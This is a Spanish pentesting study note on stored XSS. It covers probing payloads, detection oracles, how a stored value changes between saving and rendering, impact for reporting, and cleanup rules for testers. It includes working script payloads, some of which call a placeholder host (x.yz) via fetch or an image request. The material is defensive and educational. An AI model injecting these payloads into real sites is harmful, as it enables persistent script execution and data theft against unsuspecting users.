---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
Descripción: "El payload se guarda en el back-end y se sirve a todo el que cargue la página — y entre guardar y renderizar hay un pipeline que lo transforma"
Fecha de actualización: 2026-12-11
Nota previa: "[[00 - Introducción a XSS]]"
Nota siguiente: "[[02 - XSS Reflejado]]"
Area: "[[XSS.base|XSS]]"
---
<mark style="background: #ADCCFFA6;">El `Stored XSS` (o `Persistent XSS`) guarda el payload en el back-end y lo sirve de vuelta cada vez que alguien carga la página que lo muestra</mark>. Es el tipo de mayor impacto por dos razones que se suman: <mark style="background: #FFB86CA6;">alcanza a cualquier usuario que visite la página, sin necesidad de entregarle nada</mark>, y <mark style="background: #FF5582A6;">sobrevive al cierre del navegador, al logout y al parche del código</mark> — porque el payload sigue en la base de datos hasta que alguien lo borre a mano.

# Probar si una página es vulnerable

Sobre cualquier campo cuyo valor se muestre después (un comentario, un ítem de lista, un campo de perfil), el payload de sondeo estándar:

```html
<script>alert(window.origin)</script>
```

Si la aplicación no codifica la salida, el `alert` salta —al inyectarlo y también al refrescar— mostrando el origen. Confirma en el código fuente (`CTRL+U`) que el payload se insertó tal cual:

```html
<ul class="list-unstyled" id="todo"><ul><script>alert(window.origin)</script>
</ul></ul>
```

La prueba de que es almacenado y no [[02 - XSS Reflejado|reflejado]] es el refresco: <mark style="background: #FF5582A6;">recarga la página sin enviar nada y comprueba que el `alert` vuelve a saltar</mark>. Mejor aún, ábrela en una sesión distinta (otro navegador, modo incógnito, otra cuenta): si también dispara ahí, has confirmado que afecta a terceros, que es lo que de verdad pesa en el informe.

> [!important]+ Por qué `window.origin` y no `alert(1)`
> Las aplicaciones modernas componen la interfaz con `iframes` de orígenes distintos: un widget de comentarios de un tercero, una pasarela de pago, un chat de soporte, micro-frontends. <mark style="background: #FFB8EBA6;">Un formulario que parece de la aplicación principal puede estar en un `iframe` de otro dominio</mark>, y un XSS ahí vale mucho menos: ejecuta en el origen del widget, no en el de la aplicación. Mostrar `window.origin` en lugar de un `1` te dice <mark style="background: #ADCCFFA6;">en qué origen has conseguido ejecución</mark>, que —como se ve en la [[00 - Introducción a XSS|introducción]]— es lo que determina el impacto. Es un hábito que cuesta cero y evita reportar como crítico algo que ejecuta en un sandbox irrelevante.

## Cuando `alert()` no sirve como oráculo

`alert()`<mark style="background: #FF5582A6;"> falla en bastantes contextos modernos</mark>, y confundir "no salta la alerta" con "no hay XSS" es un falso negativo caro. Los navegadores bloquean los diálogos modales en `iframes` cross-origin y en `iframes` con `sandbox` sin `allow-modals`; tampoco verás nada si el payload ejecuta en un contexto sin interfaz (un *headless* que genera un PDF, un bot de previsualización de enlaces).

La jerarquía de oráculos, de menos a más fiable:

```html
<!-- 1. Visual, cómodo, pero bloqueable -->
<script>alert(window.origin)</script>
<script>print()</script>              <!-- no lo bloquean los mismos filtros que alert -->
<plaintext>                            <!-- rompe el render del resto de la página: muy visible -->

<!-- 2. Observable en DevTools aunque no haya UI -->
<script>console.log('xss:'+window.origin)</script>
<script>document.title='xss'</script>

<!-- 3. El oráculo definitivo: que el navegador te llame a casa -->
<script>fetch('https://x.yz/?o='+encodeURIComponent(origin))</script>
<script>new Image().src='https://x.yz/?o='+origin</script>
```

<mark style="background: #FF5582A6;">El callback de red es el único que funciona siempre</mark>, porque no depende de que haya una interfaz, un humano mirando o permiso para abrir modales: si la petición llega a tu servidor, hubo ejecución. `new Image().src` crea una imagen en memoria y el navegador pide esa URL sin preguntar; `fetch` hace lo mismo de forma explícita y permite enviar datos en el cuerpo. Herramientas como `interactsh` o *Burp Collaborator* te dan el receptor sin montar nada.

> [!warning]+ El callback también tiene su punto ciego
> Una [[04 - Content Security Policy (CSP)|CSP]] con `connect-src`/`img-src` restrictivos bloquea la salida: el payload **ejecuta** y tú no recibes nada. Si sospechas que es el caso, combina oráculos — un `document.title` o un `console.log` te confirma la ejecución dentro del navegador aunque la exfiltración esté cortada.

# El pipeline: entre guardar y renderizar pasan cosas

Aquí está la diferencia entre el laboratorio y una aplicación real, y es lo que el material clásico no cuenta. <mark style="background: #ADCCFFA6;">Tu payload recorre cuatro etapas, y cada una puede transformarlo</mark>:

```mermaid
flowchart LR
    A["1. Inyección<br>(petición HTTP)"] --> B["2. Validación<br>y normalización"]
    B --> C["3. Almacenamiento<br>(BD / cache / fichero)"]
    C --> D["4. Renderizado<br>(una o varias vistas)"]
    D --> E[("¿Llega intacto<br>y en un contexto<br>ejecutable?")]
```

Qué puede romperlo en cada paso, y qué hacer:

| **Etapa**      | **Transformación típica**                                               | **Síntoma y respuesta**                                                                     |
| -------------- | ----------------------------------------------------------------------- | ------------------------------------------------------------------------------------------- |
| *Validación*     | Codificación en **entrada** (`htmlspecialchars` al guardar)             | Verás `&lt;script&gt;` almacenado. El contexto está cerrado por esa vía: busca otro campo   |
| *Almacenamiento* | **Truncamiento** por longitud de columna (`VARCHAR(64)`)                | El payload llega cortado. Acórtalo: `<svg onload=fetch('//x.yz')>` cabe en 29 caracteres    |
| *Almacenamiento* | Colación/charset de la BD comiéndose caracteres                         | Prueba variantes sin caracteres exóticos                                                    |
| *Renderizado*    | Codificación en **salida**, correcta en una vista e inexistente en otra | <mark style="background: #FF5582A6;">La oportunidad: buscar la vista que no codifica</mark> |

> [!important]+ "Se guarda una vez, se renderiza en muchos sitios"
> Es la metodología central del XSS almacenado y lo que más hallazgos produce. <mark style="background: #FFB86CA6;">Un mismo valor almacenado —digamos tu nombre de perfil— se renderiza en la cabecera, en el listado de usuarios, en el detalle, en la exportación a CSV, en el email de notificación, en el panel de administración y en la API</mark>. Son rutas de código distintas, escritas por personas distintas, en momentos distintos. Basta que **una** no codifique.
>
> El procedimiento: siembra un **canario inofensivo pero detectable** (`zq1'"<>zq1`) en cada campo almacenable, recorre después toda la aplicación —y las exportaciones, y los correos— buscando donde aparece, y comprueba en cuál de esas apariciones los caracteres llegan crudos. La vista "aburrida" (un listado administrativo, una exportación) es casi siempre la que no codifica. Esa es, de hecho, la misma lógica que convierte este sondeo en [[06 - Blind XSS|blind XSS]] cuando la vista vulnerable es interna.

Vale la pena tener presente por qué el escape **en entrada** es una defensa frágil aunque parezca cómoda: codifica para un contexto concreto en el momento de guardar, y <mark style="background: #FFB8EBA6;">el dato se va a renderizar en varios contextos distintos que entonces no se conocen</mark> (HTML, atributo, JSON embebido, CSV, asunto de email). Por eso la [[13 - Prevención de XSS|prevención correcta]] codifica en **salida**, por contexto. Para el atacante la consecuencia es directa: cuando veas que una aplicación escapa en entrada, busca el contexto para el que ese escape no estaba pensado.

# Impacto: por qué es el tipo que más vale

Tres consecuencias que conviene saber articular en un informe:

- **Cero interacción**. El reflejado necesita que la víctima haga clic en tu enlace; el almacenado dispara porque la gente usa la aplicación con normalidad. En CVSS eso es la diferencia entre `UI:R` (*User Interaction: Required*) y `UI:N`, y mueve la puntuación de forma significativa.
- **Alcance de selección**. Si el payload está en un recurso que ve la administración —una solicitud pendiente, un ticket, un informe de abuso—, eliges a tu víctima: la cuenta con más privilegios.
- **Potencial de gusano**. Si el payload, desde la sesión de la víctima, puede volver a escribir en el mismo campo almacenable, se autorreplica. Es exactamente lo que hizo el [Samy Worm](https://en.wikipedia.org/wiki/Samy_(computer_worm)) con un millón de perfiles de MySpace en 24 horas. En un informe, señalar la autorreplicabilidad es lo que separa un `high` de un `critical`.

> [!danger]+ Un payload almacenado es basura que dejas en producción
> A diferencia del reflejado, <mark style="background: #FF5582A6;">lo que inyectas se queda ahí</mark>: en la base de datos del cliente, visible a usuarios reales, hasta que alguien lo borre. Tres reglas no negociables:
> - **Payload inofensivo**. `fetch` a tu colaborador o un `console.log`; nunca un `alert` que moleste a usuarios reales, ni un *defacement*, ni nada que altere la interfaz de un tercero.
> - **Documenta la ubicación exacta** de cada payload que siembres (qué campo, qué registro, qué ID) y entrégala en el informe para que puedan purgarla. Un hallazgo bien reportado incluye las instrucciones de limpieza.
> - **Límpialo tú si puedes**. Si el campo es editable, vacíalo al terminar la prueba.

El siguiente tipo no persiste: se refleja en la respuesta inmediata y por eso plantea un problema de **entrega** que el almacenado no tiene. Es el [[02 - XSS Reflejado]].

Un vector de almacenamiento que no pasa por la base de datos: **el fichero subido**. Si el servidor lo devuelve desde su propio origen con un `Content-Type` renderizable, el `.html` o el `.svg` subido es XSS almacenado sin tocar ningún campo de formulario — ver [[10 - El fichero servido - sniffing, Content-Disposition y Service Workers|el fichero servido]].

> [!info]+ Fuentes de referencia
> - [PortSwigger — Stored XSS](https://portswigger.net/web-security/cross-site-scripting/stored)
> - [OWASP WSTG — Testing for Stored Cross Site Scripting](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/02-Testing_for_Stored_Cross_Site_Scripting)
> - [MDN — Window.alert() y diálogos en iframes](https://developer.mozilla.org/en-US/docs/Web/API/Window/alert) — por qué el oráculo falla en contextos cross-origin y sandboxed.
